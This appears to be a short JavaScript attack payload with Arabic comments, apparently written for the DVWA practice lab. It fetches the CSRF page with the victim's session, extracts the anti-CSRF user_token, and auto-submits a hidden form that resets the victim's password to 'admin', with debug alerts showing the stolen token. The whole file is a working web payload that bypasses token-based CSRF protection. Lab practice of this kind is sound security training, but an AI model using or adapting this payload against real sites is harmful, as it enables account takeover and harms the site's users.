// payload.js - Debug version
fetch('/DVWA/vulnerabilities/csrf/', {credentials:'include'})
.then(r => r.text())
.then(t => {
    // استخراج الـ user_token
    var m = t.match(/user_token'?\s+value='([^']+)'/);
    if (m) {
        var token = m[1];
        // خطوة Debug: اعرض التوكن
        alert("CSRF Token: " + token);

        // فورم تغيير الباسورد
        var f = document.createElement('form');
        f.method = 'POST';
        f.action = '/DVWA/vulnerabilities/csrf/';
        f.innerHTML = '<input type=hidden name=password_new value=admin>' +
                      '<input type=hidden name=password_conf value=admin>' +
                      '<input type=hidden name=Change value=Change>' +
                      '<input type=hidden name=user_token value='+token+'>';
        document.body.appendChild(f);
        f.submit();
    } else {
        alert('Token not found');
    }
})
.catch(e => alert('Error: ' + e));
